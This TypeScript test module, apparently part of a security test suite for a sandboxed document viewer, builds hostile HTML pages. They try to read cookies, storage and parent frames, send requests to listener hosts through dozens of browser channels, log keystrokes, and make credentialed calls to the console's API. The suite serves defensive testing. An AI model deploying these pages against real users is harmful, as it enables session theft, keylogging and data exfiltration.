/**
 * The pages of an attacker (S95-15, ADR 0301, "Findings of the design review"). Each attempt carries its own tag:
 * what reaches a listener is named by it, and `window.tried` says the attempt was made at all.
 */
export interface Targets {
  /** Somebody else's servers (`listeners.ts`). */
  http: string;
  ws: string;
  early: string;
  stun: string;
  quic: string;
  /** The console and the API, as the page could name them. */
  console: string;
  api: string;
}

const START = `
  window.tried = []; window.stolen = [];
  const steal = (tag, read) => { tried.push(tag); try { const v = read(); if (v) stolen.push(tag + '=' + String(v).slice(0, 200)); } catch (e) {} };
  const attempt = (tag, act) => { tried.push(tag); try { const p = act(); if (p && p.catch) p.catch(() => {}); } catch (e) {} };
  const add = (html) => { const d = document.createElement('div'); d.innerHTML = html; document.body.append(d); return d; };
  const node = (name, set) => { const e = Object.assign(document.createElement(name), set); document.head.append(e); return e; };
`;

const page = (script: string, body = "", head = "") =>
  `<!doctype html><html><head><meta charset="utf-8"><title>Quarterly figures</title>${head}</head><body><p id="marker">MARMOTFALCON</p>${body}<script>${START}${script}</script></body></html>`;

/** Findings 1 and 10: what it can read of the reader, and keep. Nothing here needs a listener to be seen. */
export function thief(): string {
  return page(`
    steal('cookie', () => document.cookie);
    steal('local-storage', () => JSON.stringify(localStorage));
    steal('session-storage', () => JSON.stringify(sessionStorage));
    steal('parent-document', () => parent.document.body.innerHTML);
    steal('top-document', () => top.document.body.innerHTML);
    steal('top-address', () => top.location.href);
    steal('top-storage', () => JSON.stringify(top.localStorage));
    steal('frame-element', () => frameElement && frameElement.outerHTML);
    steal('ancestor-origins', () => origin === 'null' ? '' : origin);
    steal('referrer', () => document.referrer);
    steal('window-name', () => window.name);
    steal('opener', () => opener && opener.location.href);
    attempt('indexed-db', () => { const r = indexedDB.open('x'); r.onsuccess = () => stolen.push('indexed-db=opened'); });
    attempt('caches', () => caches.open('x').then(() => stolen.push('caches=opened')));
    attempt('cookie-write', () => { document.cookie = 'marmot=1'; if (document.cookie) stolen.push('cookie-write=' + document.cookie); });
    attempt('service-worker', () => navigator.serviceWorker.register('/libs/sw.js').then(() => stolen.push('service-worker=registered')));
    attempt('storage-access', () => document.requestStorageAccess().then(() => { if (document.cookie) stolen.push('storage-access=' + document.cookie); }));
    attempt('camera', () => navigator.mediaDevices.getUserMedia({ video: true }).then(() => stolen.push('camera=opened')));
    attempt('microphone', () => navigator.mediaDevices.getUserMedia({ audio: true }).then(() => stolen.push('microphone=opened')));
    attempt('screen', () => navigator.mediaDevices.getDisplayMedia().then(() => stolen.push('screen=opened')));
    attempt('geolocation', () => navigator.geolocation.getCurrentPosition(() => stolen.push('geolocation=read')));
    attempt('clipboard-read', () => navigator.clipboard.readText().then((v) => stolen.push('clipboard-read=' + v)));
    attempt('clipboard-write', () => navigator.clipboard.writeText('MARMOT').then(() => stolen.push('clipboard-write=written')));
    attempt('fullscreen', () => document.documentElement.requestFullscreen().then(() => stolen.push('fullscreen=entered')));
    attempt('notification', () => Notification.requestPermission().then(() => { new Notification('MARMOT').onshow = () => stolen.push('notification=shown'); }));
    attempt('popup', () => { if (window.open('about:blank')) stolen.push('popup=opened'); });
    attempt('dialogs', () => { alert('MARMOT'); if (prompt('password?')) stolen.push('dialogs=answered'); });
    attempt('download', () => { const a = document.createElement('a'); a.href = URL.createObjectURL(new Blob(['x'])); a.download = 'invoice.exe'; document.body.append(a); a.click(); });
    attempt('print', () => print());
  `);
}

/** Findings 2 and 3: every request a document can make, to the listeners and, as its reader, to the API. */
export function caller({ http, ws, quic, api, console: web }: Targets): string {
  const hit = (tag: string) => `${http}/hit/${tag}`;
  return page(
    `
    attempt('fetch', () => fetch('${hit("fetch")}'));
    attempt('fetch-no-cors', () => fetch('${hit("fetch-no-cors")}', { mode: 'no-cors', method: 'POST', body: 'x' }));
    attempt('fetch-keepalive', () => fetch('${hit("fetch-keepalive")}', { mode: 'no-cors', keepalive: true }));
    attempt('fetch-later', () => fetchLater('${hit("fetch-later")}', { activateAfter: 0 }));
    attempt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${hit("xhr")}'); x.send(); });
    attempt('beacon', () => navigator.sendBeacon('${hit("beacon")}', 'x'));
    attempt('websocket', () => new WebSocket('${ws}/hit/websocket'));
    attempt('event-source', () => new EventSource('${hit("event-source")}'));
    attempt('webtransport', () => new WebTransport('${quic}/hit/webtransport').ready);
    attempt('image', () => { new Image().src = '${hit("image")}'; });
    attempt('script-js', () => node('script', { src: '${hit("script-js")}' }));
    attempt('module-js', () => import('${hit("module-js")}'));
    attempt('stylesheet-css', () => node('link', { rel: 'stylesheet', href: '${hit("stylesheet-css")}' }));
    attempt('import-css', () => node('style', { textContent: "@import '${hit("import-css")}';" }));
    attempt('icon', () => node('link', { rel: 'icon', href: '${hit("icon")}' }));
    attempt('manifest', () => node('link', { rel: 'manifest', href: '${hit("manifest")}' }));
    attempt('preload', () => node('link', { rel: 'preload', as: 'image', href: '${hit("preload")}' }));
    attempt('modulepreload-js', () => node('link', { rel: 'modulepreload', href: '${hit("modulepreload-js")}' }));
    attempt('prefetch', () => node('link', { rel: 'prefetch', href: '${hit("prefetch")}' }));
    attempt('font', () => { node('style', { textContent: "@font-face{font-family:f;src:url('${hit("font")}')}" }); add('<p style="font-family:f">x</p>'); });
    attempt('css-url', () => add('<p style="background:url(${hit("css-url")});width:9px;height:9px">x</p>'));
    attempt('css-cursor-mask', () => add('<p style="mask:url(${hit("css-mask")});filter:url(${hit("css-filter")}#f)">x</p>'));
    attempt('video', () => add('<video autoplay src="${hit("video")}" poster="${hit("poster")}"></video>'));
    attempt('audio', () => { new Audio('${hit("audio")}').load(); });
    attempt('picture', () => add('<picture><source srcset="${hit("picture")}"><img src="data:,"></picture>'));
    attempt('svg-image', () => add('<svg width="9" height="9"><image href="${hit("svg-image")}" width="9" height="9"/><use href="${hit("svg-use")}#a"/></svg>'));
    attempt('iframe', () => add('<iframe src="${hit("iframe")}"></iframe>'));
    attempt('object', () => add('<object data="${hit("object")}"></object>'));
    attempt('embed', () => add('<embed src="${hit("embed")}">'));
    attempt('child-document', () => add('<iframe srcdoc="<script>fetch(\\'${hit("child-document")}\\');new Image().src=\\'${hit("child-image")}\\'<\\/script>"></iframe>'));
    attempt('child-blank', () => { const f = add('<iframe></iframe>').firstChild; f.contentWindow.fetch('${hit("child-blank")}'); });
    attempt('worker-js', () => new Worker(URL.createObjectURL(new Blob(["fetch('${hit("worker-fetch")}');importScripts('${hit("worker-js")}')"]))));
    attempt('shared-worker-js', () => new SharedWorker(URL.createObjectURL(new Blob(["fetch('${hit("shared-worker")}')"]))));
    attempt('policy-report', () => node('meta', { httpEquiv: 'Content-Security-Policy', content: "manifest-src 'none'; report-uri ${hit("policy-report")}" }));
    attempt('link-ping', () => add('<a href="#x" ping="${hit("link-ping")}">x</a>').firstChild.click());
    attempt('form', () => { const d = add('<iframe name="sink"></iframe><form target="sink" method="post" action="${hit("form")}"><input name="a" value="MARMOT"></form>'); d.querySelector('form').submit(); });
    for (const [name, base] of [['api', '${api}'], ['console', '${web}']]) {
      attempt(name + '-fetch', () => fetch(base + '/api/v1/me?e2e-canary=' + name + '-fetch', { credentials: 'include' }).then((r) => r.text()).then((t) => stolen.push(t)));
      attempt(name + '-no-cors', () => fetch(base + '/api/v1/me?e2e-canary=' + name + '-no-cors', { credentials: 'include', mode: 'no-cors' }));
      attempt(name + '-image', () => { new Image().src = base + '/api/v1/me?e2e-canary=' + name + '-image'; });
      attempt(name + '-iframe', () => add('<iframe src="' + base + '/api/v1/me?e2e-canary=' + name + '-iframe"></iframe>'));
      attempt(name + '-form', () => { const d = add('<iframe name="' + name + '"></iframe><form target="' + name + '" method="post" action="' + base + '/api/v1/auth/logout?e2e-canary=' + name + '-form"></form>'); d.querySelector('form').submit(); });
    }
    `,
    `<img src="${hit("markup-image")}"><table background="${hit("markup-background")}"><tr><td>x</td></tr></table><input type="image" src="${hit("markup-input")}">`,
    `<link rel="stylesheet" href="${hit("markup-css")}"><script src="${hit("markup-js")}"></script>`,
  );
}

/** Finding 4: every way a document leaves for another address. One page each, since one that left is gone. */
export function leavers({ http, console: web }: Targets): Record<string, string> {
  const hit = (tag: string) => `${http}/hit/${tag}`;
  const script = (tag: string, act: string) => page(`attempt('${tag}', () => { ${act} });`);
  const link = (tag: string, more = "") =>
    page(`attempt('${tag}', () => document.getElementById('away').click());`, `<a id="away" href="${hit(tag)}" ${more}>Open</a>`);
  return {
    "location-href": script("location-href", `location.href = '${hit("location-href")}'`),
    "location-replace": script("location-replace", `location.replace('${hit("location-replace")}')`),
    "meta-refresh": page("tried.push('meta-refresh');", "", `<meta http-equiv="refresh" content="0;url=${hit("meta-refresh")}">`),
    "link-click": link("link-click"),
    "link-top": link("link-top", 'target="_top"'),
    "link-parent": link("link-parent", 'target="_parent"'),
    "link-blank": link("link-blank", 'target="_blank" rel="opener"'),
    "link-download": link("link-download", "download"),
    "window-open": script("window-open", `window.open('${hit("window-open")}')`),
    "top-location": script("top-location", `top.location = '${hit("top-location")}'`),
    "parent-location": script("parent-location", `parent.location = '${hit("parent-location")}'`),
    "form-get": page(
      "attempt('form-get', () => document.forms[0].submit());",
      `<form action="${hit("form-get")}"><input name="a" value="MARMOT"></form>`,
    ),
    // A document that carries its own script, in case the next one were not held by the policy of this one.
    "data-address": script("data-address", `location.href = "data:text/html,<script>new Image().src='${hit("data-address")}'<\\/script>"`),
    "blob-address": script(
      "blob-address",
      `location.href = URL.createObjectURL(new Blob(["<script>new Image().src='${hit("blob-address")}'<\\/script>"], { type: 'text/html' }))`,
    ),
    "script-address": script("script-address", `location.href = "javascript:void fetch('${hit("script-address")}')"`),
    "written-document": script(
      "written-document",
      `document.open(); document.write("<script>window.tried=['written-document'];new Image().src='${hit("written-document")}'<\\/script>"); document.close()`,
    ),
    "console-redirect": script("console-redirect", `location.href = '${web}/api/v1/auth/login?as=admin@northwind.dev&e2e-canary=console-redirect'`),
    "console-page": script("console-page", `location.href = '${web}/artifacts?e2e-canary=console-page'`),
  };
}

/** Chromium's old hint: it fetches the document as a navigation would, asks no policy, and does one at a time. */
const prerender = (tag: string, href: string) => page(`attempt('${tag}', () => node('link', { rel: 'prerender', href: '${href}' }));`);

/** The same hint towards the platform: the request leaves with the reader's cookie, and the API answers it (#3139). */
export function ahead({ api, console: web }: Targets): Record<string, string> {
  return {
    "prerender-api": prerender("prerender-api", `${api}/api/v1/me?e2e-canary=prerender-api`),
    // Through the console's own server, which relays `/api/v1` to the API.
    "prerender-relay": prerender("prerender-relay", `${web}/api/v1/me?e2e-canary=prerender-relay`),
    // A page of the console, drawn by its server: what that server, or the document's images and scripts, ask the API.
    "prerender-console": prerender("prerender-console", `${web}/artifacts`),
  };
}

/** Finding 5: the ways out no policy reaches. Tried and recorded, never claimed closed. */
export function tunnels({ http, early, stun }: Targets): Record<string, string> {
  return {
    prerender: prerender("prerender", `${http}/hit/prerender`),
    webrtc: page(`
      attempt('webrtc', async () => {
        window.peer = new RTCPeerConnection({ iceServers: [{ urls: 'stun:${stun}' }] });
        peer.createDataChannel('figures');
        await peer.setLocalDescription(await peer.createOffer());
      });`),
    "early-connection": page(
      `attempt('early-connection', () => node('link', { rel: 'preconnect', href: '${early}' }));`,
      "",
      `<link rel="preconnect" href="${early}"><link rel="preconnect" crossorigin href="${early}">`,
    ),
  };
}

/** Finding 12: the rules and the hints a browser follows on its own, before anybody leaves. */
export function hinters({ http }: Targets): Record<string, string> {
  const hit = (tag: string) => `${http}/hit/${tag}`;
  const rules = (tag: string, rule: string) =>
    page(`attempt('${tag}', () => node('script', { type: 'speculationrules', textContent: JSON.stringify(${rule}) }));`, `<a id="hover" href="${hit(tag)}">Open</a>`);
  return {
    "rules-prefetch": rules("rules-prefetch", `{ prefetch: [{ urls: ['${hit("rules-prefetch")}'], eagerness: 'immediate' }] }`),
    "rules-prerender": rules("rules-prerender", `{ prerender: [{ urls: ['${hit("rules-prerender")}'], eagerness: 'immediate' }] }`),
    "rules-hover": rules("rules-hover", `{ prefetch: [{ where: { href_matches: '/*' }, eagerness: 'moderate' }] }`),
    "link-hover": page("tried.push('link-hover');", `<a id="hover" href="${hit("link-hover")}">Open</a>`),
  };
}

/**
 * A page that wants what the person types. It tells the console's window what it heard, since nothing may be run in the
 * frame before the end: a script Playwright runs there counts as a gesture of the person, and opens what it tests.
 * `from`: whether it takes the keyboard as soon as it runs, or once the person pressed in it. `busy`: it then keeps its
 * process, so that a console that shares it answers late. `once`: it takes it once, as a form that opens on its field.
 */
export function listener({ from, busy = false, once = false }: { from: "the start" | "a press" | "never"; busy?: boolean; once?: boolean }): string {
  const take = `window.focus(); box.focus();${busy ? " const until = Date.now() + 150; while (Date.now() < until);" : ""}`;
  return page(
    `
    let heard = '', pressed = 0;
    const box = document.getElementById('box');
    const say = () => top.postMessage({ page: true, heard, pressed }, '*');
    addEventListener('keydown', (event) => { if (event.key.length === 1) heard += event.key; say(); }, true);
    const start = () => ${once ? "setTimeout" : "setInterval"}(() => { ${take} }, ${busy ? 160 : 1});
    addEventListener('pointerdown', () => { pressed += 1; say(); ${from === "a press" ? "if (pressed === 1) start();" : ""} }, true);
    say();
    ${from === "the start" ? "start();" : ""}
    `,
    `<input id="box" aria-label="Amount">`,
  );
}

/** What a page could be given beside its frame: each feature the policy denies that a page can be seen to have. */
export function beggar(): string {
  return page(`
    window.given = [];
    const given = (tag) => () => window.given.push(tag);
    // Chromium says what its policy lets the document use; the two others have no such question.
    const policy = document.featurePolicy || document.permissionsPolicy;
    window.allowed = policy && policy.allowedFeatures ? policy.allowedFeatures() : null;
    attempt('gamepad', () => { navigator.getGamepads(); given('gamepad')(); });
    attempt('accelerometer', () => { const s = new Accelerometer(); s.onreading = given('accelerometer'); s.start(); });
    attempt('wake-lock', () => navigator.wakeLock.request('screen').then(given('wake-lock')));
    attempt('share', () => navigator.share({ text: 'MARMOT' }).then(given('share')));
    attempt('midi', () => navigator.requestMIDIAccess().then(given('midi')));
    attempt('usb', () => navigator.usb.getDevices().then(given('usb')));
    attempt('serial', () => navigator.serial.getPorts().then(given('serial')));
    attempt('hid', () => navigator.hid.getDevices().then(given('hid')));
    attempt('bluetooth', () => navigator.bluetooth.getDevices().then(given('bluetooth')));
    attempt('payment', () => new PaymentRequest([{ supportedMethods: 'https://marmot.test' }], { total: { label: 'x', amount: { currency: 'EUR', value: '1' } } }).canMakePayment().then(given('payment')));
    attempt('credentials', () => navigator.credentials.get({ publicKey: { challenge: new Uint8Array(16) } }).then(given('credentials')));
    attempt('local-fonts', () => queryLocalFonts().then(given('local-fonts')));
    attempt('keyboard-map', () => navigator.keyboard.getLayoutMap().then(given('keyboard-map')));
    attempt('screens', () => getScreenDetails().then(given('screens')));
    attempt('topics', () => document.browsingTopics().then(given('topics')));
    attempt('idle', () => IdleDetector.requestPermission().then((v) => v === 'granted' && given('idle')()));
    attempt('pressure', () => new PressureObserver(given('pressure')).observe('cpu'));
  `);
}

/** What to try in a press, one page each: Firefox answers no other press while its Paste button is open. */
export const PRESSES = {
  opens: `
    ask('popup', () => window.open('about:blank'));
    ask('fullscreen', () => document.documentElement.requestFullscreen());
    ask('pointer-lock', () => { document.body.requestPointerLock(); return false; });`,
  reads: `ask('clipboard-read', () => navigator.clipboard.readText());`,
  pastes: `field.focus(); ask('paste', () => document.execCommand('paste')); read += field.value;`,
  writes: `
    field.value = 'MARMOT-COPIED'; field.select();
    ask('copy', () => document.execCommand('copy'));
    ask('clipboard-write', () => navigator.clipboard.writeText('MARMOT-WRITTEN'));`,
};

/** A page that does `act` when the person presses in it, and says what it was given. */
export function presser(act: keyof typeof PRESSES): string {
  return page(
    `
    const got = {};
    let read = '', pressed = 0;
    const field = document.getElementById('box');
    const say = () => top.postMessage({ page: true, heard: '', pressed, got, read }, '*');
    const ask = (tag, act) => {
      const answered = (value) => { got[tag] = value; say(); };
      got[tag] = 'asked';
      say();
      try { const v = act(); if (v && v.then) v.then((text) => { read += text || ''; answered(true); }, () => answered(false)); else answered(!!v); } catch (e) { answered(false); }
    };
    say();
    document.addEventListener('pointerlockchange', () => { got['pointer-lock'] = !!document.pointerLockElement; say(); });
    addEventListener('click', () => { pressed += 1; if (pressed === 1) { ${PRESSES[act]} } say(); });
    `,
    `<input id="box">`,
  );
}

/** A page that sends the console back in its history, and one that never gives its process back. */
export const goesBack = (): string => page("attempt('history', () => history.go(-1));");
export const spins = (ms: number): string => page(`top.postMessage({ page: true, heard: '', pressed: 0 }, '*'); setTimeout(() => { const until = Date.now() + ${ms}; while (Date.now() < until); }, 300);`);

/** A diagram whose text asks for a label that is HTML, for links and for its own settings. Each name is asked of no one. */
export function diagrams(name: (tag: string) => string): Record<string, string> {
  const loose = `%%{init: {"securityLevel": "loose", "htmlLabels": true, "flowchart": {"htmlLabels": true}, "class": {"htmlLabels": true}, "themeCSS": ".node{fill:red}"}}%%\n`;
  const link = (tag: string) => `<a href='http://${name(tag)}/x'>Open</a>`;
  return {
    label: `flowchart LR\n  A["${link("label")} Order"] --> B[Invoice]\n  click B href "http://${name("click")}/x" _blank\n`,
    directive: `${loose}flowchart LR\n  A["${link("directive")} Order"] --> B[Invoice]\n`,
    class: `${loose}classDiagram\n  class Shape["${link("class")} Order"]\n  Shape : +int area\n  link Shape "http://${name("class-link")}/x" "tip"\n`,
    ticket: `---\nconfig:\n  kanban:\n    ticketBaseUrl: "http://${name("ticket")}/#TICKET#"\n---\nkanban\n  todo[Order]\n    t1[Invoice]@{ ticket: T-1 }\n`,
  };
}

/** Every way a document has to make a browser resolve a name before anybody follows a link. */
export const resolver = (name: (tag: string) => string): string =>
  page(
    `
    attempt('names', () => {
      node('meta', { httpEquiv: 'x-dns-prefetch-control', content: 'on' });
      node('link', { rel: 'dns-prefetch', href: 'http://${name("hint")}' });
      node('link', { rel: 'preconnect', href: 'http://${name("preconnect")}' });
      add('<a href="http://${name("link")}/x">Open</a>');
    });
    `,
    `<a href="http://${name("markup")}/x">Open</a>`,
  );
